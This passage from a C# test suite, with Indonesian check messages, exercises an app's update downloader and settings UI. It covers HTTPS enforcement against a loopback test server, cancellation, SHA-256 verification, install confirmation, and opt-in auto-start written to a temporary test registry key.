            try{strict.GetStringAsync("http://127.0.0.1:"+server.Port+"/x",1024,CancellationToken.None).GetAwaiter().GetResult();}catch(UpdateException){strictReject=true;}catch(AggregateException ae){strictReject=ae.InnerException is UpdateException;}
            Check(strictReject,"Transport produksi menolak URL non-HTTPS");
        }
        using(var server=new MiniHttpServer(null,new byte[]{1,2,3,4,5})){
            var tr=new HttpUpdateTransport{EnforceOfficialHosts=false};
            string dest=Path.Combine(tempRoot,"http-download.bin");
            tr.DownloadAsync("http://127.0.0.1:"+server.Port+"/asset.zip",dest,1024,null,CancellationToken.None).GetAwaiter().GetResult();
            Check(File.Exists(dest)&&new FileInfo(dest).Length==5,"HttpUpdateTransport mengunduh berkas utuh");
        }
        using(var server=new MiniHttpServer(null,new byte[100],true)){
            var tr=new HttpUpdateTransport{EnforceOfficialHosts=false};
            string dest=Path.Combine(tempRoot,"http-cancel.bin");
            using(var cts=new CancellationTokenSource()){
                var task=tr.DownloadAsync("http://127.0.0.1:"+server.Port+"/slow.zip",dest,1024,delegate(long a,long b){cts.Cancel();},cts.Token);
                bool canceled=false;try{task.GetAwaiter().GetResult();}catch(OperationCanceledException){canceled=true;}catch(AggregateException ae){canceled=ae.InnerException is OperationCanceledException;}
                Check(canceled,"HttpUpdateTransport bisa dibatalkan saat streaming");
            }
            Check(!File.Exists(dest),"Berkas unduhan HTTP parsial dihapus saat cancel");
        }
        var offline=new HttpUpdateTransport();
        bool offlineOk=false;
        try{offline.GetStringAsync("https://127.0.0.1:1/never",1024,CancellationToken.None).GetAwaiter().GetResult();}catch(UpdateException){offlineOk=true;}catch(AggregateException ae){offlineOk=ae.InnerException is UpdateException;}
        Check(offlineOk,"Transport produksi menangani koneksi gagal dengan UpdateException");
    }
    sealed class MiniHttpServer : IDisposable {
        readonly System.Net.Sockets.TcpListener listener;
        readonly Thread thread;
        volatile bool stop;
        public int Port;
        public MiniHttpServer(string text,byte[] bytes,bool slow=false){
            listener=new System.Net.Sockets.TcpListener(System.Net.IPAddress.Loopback,0);listener.Start();
            Port=((System.Net.IPEndPoint)listener.LocalEndpoint).Port;
            thread=new Thread(delegate(){
                try {
                    using(var client=listener.AcceptTcpClient())
                    using(var stream=client.GetStream()){
                        stream.ReadTimeout=5000;
                        var buf=new byte[4096];int n=stream.Read(buf,0,buf.Length);
                        byte[] payload=text!=null?Encoding.UTF8.GetBytes(text):bytes;
                        string header="HTTP/1.1 200 OK\r\nContent-Length: "+payload.Length+"\r\nContent-Type: "+(text!=null?"application/json":"application/zip")+"\r\nConnection: close\r\n\r\n";
                        byte[] hb=Encoding.ASCII.GetBytes(header);stream.Write(hb,0,hb.Length);
                        if(slow){
                            stream.Write(payload,0,10);stream.Flush();
                            var sw=Stopwatch.StartNew();while(!stop&&sw.ElapsedMilliseconds<5000){Thread.Sleep(20);}
                        } else {stream.Write(payload,0,payload.Length);stream.Flush();}
                    }
                } catch{}
            });
            thread.IsBackground=true;thread.Start();
        }
        public void Dispose(){stop=true;try{listener.Stop();}catch{}}
    }

    static void TestUi(string builtExe){
        Section("UI: alur manual/otomatis, auto-start, konfirmasi, nonblocking");
        string ver=AppInfo.Version;
        AppSettings.OverridePath=Path.Combine(tempRoot,"ui-settings.json");
        if(File.Exists(AppSettings.OverridePath))File.Delete(AppSettings.OverridePath);
        AutoStart.OverrideKeyPath=testKeyPath;
        CleanupTestKey();
        string pkgZip=MakePackage("pkg-ui",ver,builtExe,false,null);
        byte[] payload=File.ReadAllBytes(pkgZip);string sha=PackageValidator.Sha256File(pkgZip);
        string json=ValidReleaseJson(ver,"AB-Track-"+ver+"-Windows.zip",sha,payload.Length);
        string installDir=Path.Combine(tempRoot,"ui-install");Directory.CreateDirectory(installDir);
        string workDir=Path.Combine(tempRoot,"ui-work");

        using(var f=new AppForm()){
            f.Show();Pump(150);
            Check(f.Text.Contains(AppInfo.Version),"Judul jendela memuat versi "+AppInfo.Version);
            Check(!Find(f,"network").Visible&&!Find(f,"options").Visible,"Layar utama operator tampil saat mulai (panel tertutup)");
            var preview=Find(f,"preview");
            Check(preview.Height>=245&&preview.Width>=430,"Preview utama besar di layar operator");
            Check(Find(f,"lock").Visible&&Find(f,"pause").Visible&&Find(f,"wide").Visible&&Find(f,"zoom").Visible,"Kontrol inti operator terlihat");
            Check(!Find(f,"restore").Visible,"Transform awal tidak memenuhi layar utama");
            Check(((StudioButton)Find(f,"obs")).PillTitle.Contains("Demo")&&Find(f,"tracking").Text.Contains("PAUSED"),"Status demo awal jelas");
            Click(f,"settings");
            Check(Find(f,"options").Visible&&!Find(f,"network").Visible,"Setelan terbuka");
            foreach(string id in new[]{"hold","holdSlider","autoStart","autoUpdate","checkUpdate","updateStatus"})Check(Find(f,id).Visible,"Setelan menampilkan "+id);
            Check(Find(f,"keepSize").Visible,"Pertahankan ukuran tetap terlihat di workspace");
            foreach(string id in new[]{"sensitivity","motion","restore","autoZoom200","diagState","debugLog","sceneTitle"})Check(!Find(f,id).Visible,"Kontrol mode lanjutan/ahli tersembunyi: "+id);
            Check(Find(f,"detail").Visible,"Detail tracking tersedia di Setelan");
            Check(Find(f,"updateStatus").Text.Contains(AppInfo.Version),"Versi terpasang tampil di Setelan");
            var keep=(StudioButton)Find(f,"keepSize");
            var tr=(Controller)Field("tr").GetValue(f);
            Check(keep.Checked&&tr.KeepSubjectSize,"Toggle Pertahankan ukuran subjek aktif dan terhubung ke tracker");
            Click(f,"keepSize");
            Check(!keep.Checked&&!tr.KeepSubjectSize&&!AppSettings.Load().KeepSubjectSize,"Toggle ukuran mengubah tracker dan tersimpan");
            Click(f,"keepSize");
            Check(keep.Checked&&tr.KeepSubjectSize&&AppSettings.Load().KeepSubjectSize,"Toggle ukuran kembali aktif");
            Click(f,"settings");
            Check(!Find(f,"options").Visible,"Setelan tertutup untuk beralih mode");
            Click(f,"tierAdvanced");
            Check(Field("currentTier").GetValue(f).ToString()=="advanced"&&((StudioButton)Find(f,"tierAdvanced")).Selected,"Mode Lanjutan aktif");
            foreach(string id in new[]{"sensitivity","motion","autoZoom150","autoZoom175","autoZoom200","sceneTitle","keepSize"})Check(Find(f,id).Visible,"Lanjutan menampilkan "+id);
            Check(!Find(f,"restore").Visible&&!Find(f,"debugLog").Visible,"Diagnosa ahli tersembunyi di Lanjutan");
            Check(Find(f,"lock").Visible&&Find(f,"pause").Visible&&Find(f,"wide").Visible&&Find(f,"zoom").Visible&&Find(f,"keepSize").Visible,"Kontrol inti tetap tersedia di Lanjutan");
            Click(f,"tierExpert");
            Check(Field("currentTier").GetValue(f).ToString()=="expert"&&((StudioButton)Find(f,"tierExpert")).Selected,"Mode Ahli aktif");
            foreach(string id in new[]{"restore","debugLog","diagState","diagView","expertExpand"})Check(Find(f,id).Visible,"Ahli menampilkan "+id);
            Check(!Find(f,"sensitivity").Visible&&!Find(f,"autoZoom200").Visible,"Tuning Lanjutan tersembunyi di Ahli");
            Click(f,"tierBasic");
            Check(Field("currentTier").GetValue(f).ToString()=="basic"&&((StudioButton)Find(f,"tierBasic")).Selected&&!Find(f,"tierPanel").Visible,"Kembali ke mode Dasar");
            Click(f,"settings");
            Check(Find(f,"options").Visible,"Setelan terbuka kembali untuk uji pembaruan");

            var start=(StudioButton)Find(f,"autoStart");
            Check(!start.Checked,"Auto-start bawaan nonaktif");
            Click(f,"autoStart");
            string cmd=new AutoStart(testKeyPath,null).CurrentCommand();
            Check(start.Checked&&cmd.Contains(Application.ExecutablePath)&&cmd.EndsWith("--autostart"),"Toggle auto-start menulis perintah per pengguna");
            Check(realRunBefore==RealRunValue(),"Registry Run asli tidak tersentuh oleh toggle");
            Check(Find(f,"updateStatus").Text.Contains("Mulai otomatis aktif"),"Status auto-start jelas");
            Click(f,"autoStart");
            Check(!start.Checked&&!new AutoStart(testKeyPath,null).IsEnabled(),"Toggle auto-start dapat dimatikan");
            CleanupTestKey();

            var transport=new FixtureTransport{Payload=payload,JsonText=json};
            var svc=new UpdateService("0.8.4",transport,workDir,installDir);
            Field("updateService").SetValue(f,svc);
            var update=(StudioButton)Find(f,"autoUpdate");
            Check(!update.Checked&&!AppSettings.Load().AutoUpdate,"Pembaruan otomatis bawaan nonaktif");
            var timer=(System.Windows.Forms.Timer)Field("timer").GetValue(f);
            timer.Stop();
            // Lock demo target and freeze it: check must not alter framing, install, or close.
            var pane=(Preview)Field("pane").GetValue(f);
            Field("tick").SetValue(f,59);
            Field("last").SetValue(f,0d);Field("nextDetect").SetValue(f,0d);
            ((Task)Call(f,"UpdateFrame")).GetAwaiter().GetResult();
            pane.Selection=new Rectangle(222,67,25,39);Field("selecting").SetValue(f,true);
            Call(f,"Lock");
            Check(tr.State=="TRACKING","Demo terkunci untuk uji cek saat tracking");
            Window viewBefore=tr.View,goalBefore=tr.Goal;Rectangle boxBefore=tr.Box;
            Click(f,"checkUpdate");
            bool checkedOk=WaitFor(delegate{return Find(f,"updateStatus").Text.Contains("Pembaruan "+ver+" tersedia");},4000);
            Check(checkedOk&&transport.Gets==1,"Cek manual berjalan meski pembaruan otomatis mati");
            Check(Find(f,"updateStatus").Text.Contains("Terpasang "+AppInfo.Version)&&Find(f,"updateAction").Visible&&((Button)Find(f,"updateAction")).Text=="Unduh pembaruan","Status tersedia dan tombol unduh tampil");
            Check(tr.View.X==viewBefore.X&&tr.View.Y==viewBefore.Y&&tr.View.Z==viewBefore.Z&&tr.Goal.X==goalBefore.X&&tr.Goal.Z==goalBefore.Z&&tr.Box==boxBefore,"Cek saat tracking tidak mengubah framing");
            Check(!f.IsDisposed&&tr.State=="TRACKING"&&Field("stagedUpdate").GetValue(f)==null,"Cek saat tracking tidak menginstal atau menutup aplikasi");

            Click(f,"updateAction");
            bool ready=WaitFor(delegate{return Field("stagedUpdate").GetValue(f)!=null&&((Button)Find(f,"updateAction")).Text=="Pasang pembaruan";},5000);
            Check(ready&&Find(f,"updateStatus").Text.Contains("SHA-256 terverifikasi"),"Unduh+verifikasi+staging selesai dan siap dipasang");
            Check(transport.Downloads==1&&transport.LastUrl==AppInfo.DownloadPrefix+"v"+ver+"/AB-Track-"+ver+"-Windows.zip","Unduhan memakai URL aset resmi");
            Check(Directory.GetFiles(installDir).Length==0,"Mengunduh pembaruan tidak menyentuh folder instalasi");
            bool confirmCalled=false;
            Field("confirmInstall").SetValue(f,(Func<UpdateRelease,bool>)delegate{confirmCalled=true;return true;});
            Click(f,"updateAction");
            Pump(80);
            Check(!confirmCalled&&Find(f,"updateStatus").Text.Contains("ditunda")&&!f.IsDisposed,"Pasang ditolak saat tracking masih aktif");
            Check(Field("stagedUpdate").GetValue(f)!=null&&Directory.GetFiles(installDir).Length==0,"Tracking aktif tidak mengganti instalasi");
            Call(f,"Pause");
            Field("confirmInstall").SetValue(f,(Func<UpdateRelease,bool>)delegate{confirmCalled=true;return false;});
            Click(f,"updateAction");
            Pump(80);
            Check(confirmCalled&&Find(f,"updateStatus").Text.Contains("dibatalkan")&&!f.IsDisposed,"Konfirmasi batal tidak mengganti instalasi");
            Check(Field("stagedUpdate").GetValue(f)!=null&&Directory.GetFiles(installDir).Length==0,"Batal konfirmasi mempertahankan instalasi");
            // Actual confirmation dialog cancel/confirm paths.
            bool dialogCancel=false,dialogConfirm=false;
            f.BeginInvoke(new Action(delegate{
                var dlg=FindOpenDialog(f);if(dlg==null)return;
                var cancel=dlg.Controls.Find("installCancel",true);var confirm=dlg.Controls.Find("installConfirm",true);
                dialogCancel=cancel.Length==1&&confirm.Length==1;((Button)cancel[0]).PerformClick();
            }));
            bool dlgResult=(bool)Call(f,"ConfirmInstallDialog",svc.CheckAsync(CancellationToken.None).GetAwaiter().GetResult().Release);
            Check(dialogCancel&&!dlgResult,"Dialog konfirmasi Batal mengembalikan false");
            f.BeginInvoke(new Action(delegate{
                var dlg=FindOpenDialog(f);if(dlg==null)return;
                var confirm=dlg.Controls.Find("installConfirm",true);if(confirm.Length==1){dialogConfirm=true;((Button)confirm[0]).PerformClick();}
            }));
            dlgResult=(bool)Call(f,"ConfirmInstallDialog",svc.CheckAsync(CancellationToken.None).GetAwaiter().GetResult().Release);
            Check(dialogConfirm&&dlgResult,"Dialog konfirmasi Pasang mengembalikan true");

            // Offline manual check
            var oldStaged=(StagedUpdate)Field("stagedUpdate").GetValue(f);
            if(oldStaged!=null)UpdateService.TryDeleteDirectory(oldStaged.StagingDir);
            Field("stagedUpdate").SetValue(f,null);
            var off=new FixtureTransport{Offline=true};
            var offSvc=new UpdateService("0.8.4",off,workDir,installDir);
            Field("updateService").SetValue(f,offSvc);
            Click(f,"checkUpdate");
            bool offOk=WaitFor(delegate{return Find(f,"updateStatus").Text.Contains("Tidak dapat terhubung");},3000);
            Check(offOk&&Find(f,"updateStatus").Text.Contains(AppInfo.Version),"Cek manual offline menampilkan status gagal dan versi terpasang");
            Check(!Find(f,"updateAction").Visible&&!f.IsDisposed,"Offline tidak menawarkan unduhan dan aplikasi tetap jalan");

            // Cancel download
            var slow=new FixtureTransport{Payload=payload,Slow=true,JsonText=json};
            var slowSvc=new UpdateService("0.8.4",slow,Path.Combine(tempRoot,"ui-work-cancel"),installDir);
            Field("updateService").SetValue(f,slowSvc);
            Field("stagedUpdate").SetValue(f,null);
            Click(f,"checkUpdate");
            bool avail=WaitFor(delegate{return Find(f,"updateStatus").Text.Contains("tersedia")&&Find(f,"updateAction").Visible;},3000);
            Check(avail,"Cek ulang tersedia sebelum uji cancel");
            Click(f,"updateAction");
            bool downloading=WaitFor(delegate{return Find(f,"cancelUpdate").Visible&&slow.Downloads==1;},3000);
            Check(downloading,"Unduhan berjalan dan tombol Batal tampil");
            Click(f,"cancelUpdate");
            bool canceled=WaitFor(delegate{return Find(f,"updateStatus").Text.Contains("Unduhan dibatalkan");},3000);
            Check(canceled&&Field("stagedUpdate").GetValue(f)==null&&Directory.GetFiles(Path.Combine(tempRoot,"ui-work-cancel"),"*.part").Length==0,"Cancel unduhan menghentikan dan membersihkan berkas");
            Check(Find(f,"updateAction").Visible&&((Button)Find(f,"updateAction")).Text=="Unduh pembaruan","Setelah cancel bisa mencoba unduh lagi");

            // Auto mode: toggle on triggers check; status updates; no install/close.
            var autoTr=new FixtureTransport{Payload=payload,JsonText=json};
            var autoSvc=new UpdateService("0.8.4",autoTr,Path.Combine(tempRoot,"ui-work-auto"),installDir);
            Field("updateService").SetValue(f,autoSvc);
            Field("stagedUpdate").SetValue(f,null);
            Click(f,"autoUpdate");
            bool autoOk=WaitFor(delegate{return autoTr.Gets>=1&&Find(f,"updateStatus").Text.Contains("Pembaruan "+ver+" tersedia");},4000);
            Check(autoOk&&AppSettings.Load().AutoUpdate,"Mode otomatis memeriksa saat toggle aktif dan tersimpan");
            Check(Field("stagedUpdate").GetValue(f)==null&&!f.IsDisposed&&Directory.GetFiles(installDir).Length==0,"Mode otomatis tidak menginstal atau menutup aplikasi");
            Click(f,"autoUpdate");
            Check(!AppSettings.Load().AutoUpdate,"Mode otomatis bisa dimatikan");
            Check(Find(f,"checkUpdate").Enabled,"Cek manual tetap tersedia saat otomatis mati");
        }
        CleanupTestKey();

        // Startup auto mode with persisted setting
        AppSettings.OverridePath=Path.Combine(tempRoot,"ui-settings-auto.json");
        var prefs=new AppSettings{AutoUpdate=true,KeepSubjectSize=true};string err;prefs.TrySave(out err);
        AutoStart.OverrideKeyPath=testKeyPath;
        using(var f2=new AppForm()){
            var tr2=new FixtureTransport{Payload=payload,JsonText=json};
            var svc2=new UpdateService("0.8.4",tr2,Path.Combine(tempRoot,"ui-work-startup"),installDir);
            Field("updateService").SetValue(f2,svc2);
            f2.Show();
            bool autoStartup=WaitFor(delegate{return tr2.Gets>=1&&Find(f2,"updateStatus").Text.Contains("Pembaruan "+ver+" tersedia");},4500);
            Check(autoStartup&&((StudioButton)Find(f2,"autoUpdate")).Checked,"Cek otomatis saat mulai berjalan bila opt-in aktif");
            Check(!f2.IsDisposed&&Field("stagedUpdate").GetValue(f2)==null,"Cek otomatis saat mulai tidak menginstal atau menutup aplikasi");
        }
        // Auto-start launch flag never connects to OBS
        AppSettings.OverridePath=Path.Combine(tempRoot,"ui-settings-default.json");
        if(File.Exists(AppSettings.OverridePath))File.Delete(AppSettings.OverridePath);
        using(var f3=new AppForm(true)){
            f3.Show();Pump(120);
            Check(Field("bind").GetValue(f3)==null&&Field("socket").GetValue(f3)==null&&(bool)Field("demoMode").GetValue(f3),"Argumen --autostart tidak menyambung OBS otomatis");
            Check(!Find(f3,"network").Visible,"--autostart tetap di layar operator");
        }
        // Real launcher path: confirm + fake launcher closes form; target untouched.
        using(var f4=new AppForm()){
            f4.Show();Pump(100);
            Click(f4,"settings");
            string work4=Path.Combine(tempRoot,"ui-work-launch");
            var tr4=new FixtureTransport{Payload=payload,JsonText=json};
            var svc4=new UpdateService("0.8.4",tr4,work4,installDir);
            Field("updateService").SetValue(f4,svc4);
            Click(f4,"checkUpdate");
            WaitFor(delegate{return Find(f4,"updateStatus").Text.Contains("tersedia");},3000);
            Click(f4,"updateAction");
            WaitFor(delegate{return Field("stagedUpdate").GetValue(f4)!=null;},4000);
            StagedUpdate seen=null;
            Field("confirmInstall").SetValue(f4,(Func<UpdateRelease,bool>)delegate{return true;});
            Field("updateLauncher").SetValue(f4,(Func<StagedUpdate,bool>)delegate(StagedUpdate s){seen=s;return true;});
            Click(f4,"updateAction");
            Pump(120);
            Check(seen!=null&&seen.Release.VersionText==ver&&f4.IsDisposed,"Konfirmasi pasang memanggil peluncur helper lalu menutup aplikasi");
            Check(Directory.GetFiles(installDir).Length==0,"Peluncur uji tidak mengubah folder instalasi langsung");
        }
    }
    static Form FindOpenDialog(Form owner){
        foreach(Form open in Application.OpenForms)if(open!=owner&&open.Text.StartsWith("Pasang pembaruan"))return open;
        return null;
    }

    [STAThread] static int Main(string[] args){
        Application.EnableVisualStyles();
        Application.SetCompatibleTextRenderingDefault(false);
        tempRoot=Path.Combine(Path.GetTempPath(),"AB-Track-QA-Update-"+Process.GetCurrentProcess().Id);
        try {
            if(Directory.Exists(tempRoot))Directory.Delete(tempRoot,true);
            Directory.CreateDirectory(tempRoot);
            realRunBefore=RealRunValue();
            testKeyPath="Software\\AB-Track-QA\\"+Process.GetCurrentProcess().Id;
            string builtExe=Path.Combine(AppDomain.CurrentDomain.BaseDirectory,"AB-Track-"+AppInfo.Version+".exe");
            if(!File.Exists(builtExe))throw new Exception("EXE build tidak ditemukan: "+builtExe);
            TestSettingsAndStartup();
            TestReleaseParsing();
            TestDownloadAndZip(builtExe);
            TestInstaller(builtExe);
            TestHttpTransport(builtExe);
            TestUi(builtExe);
            Check(realRunBefore==RealRunValue(),"Registry Run asli tetap tidak berubah di akhir suite");
            Console.WriteLine(pass+" PASS, "+fail+" FAIL");
            return fail==0?0:1;
        } catch(Exception ex){
            Console.WriteLine("ERROR "+ex);
            return 2;
        } finally {
            CleanupTestKey();
            try{AppSettings.OverridePath=null;AutoStart.OverrideKeyPath=null;AutoStart.OverrideValueName=null;}catch{}
            try{if(Directory.Exists(tempRoot))Directory.Delete(tempRoot,true);}catch{}
        }
    }
}
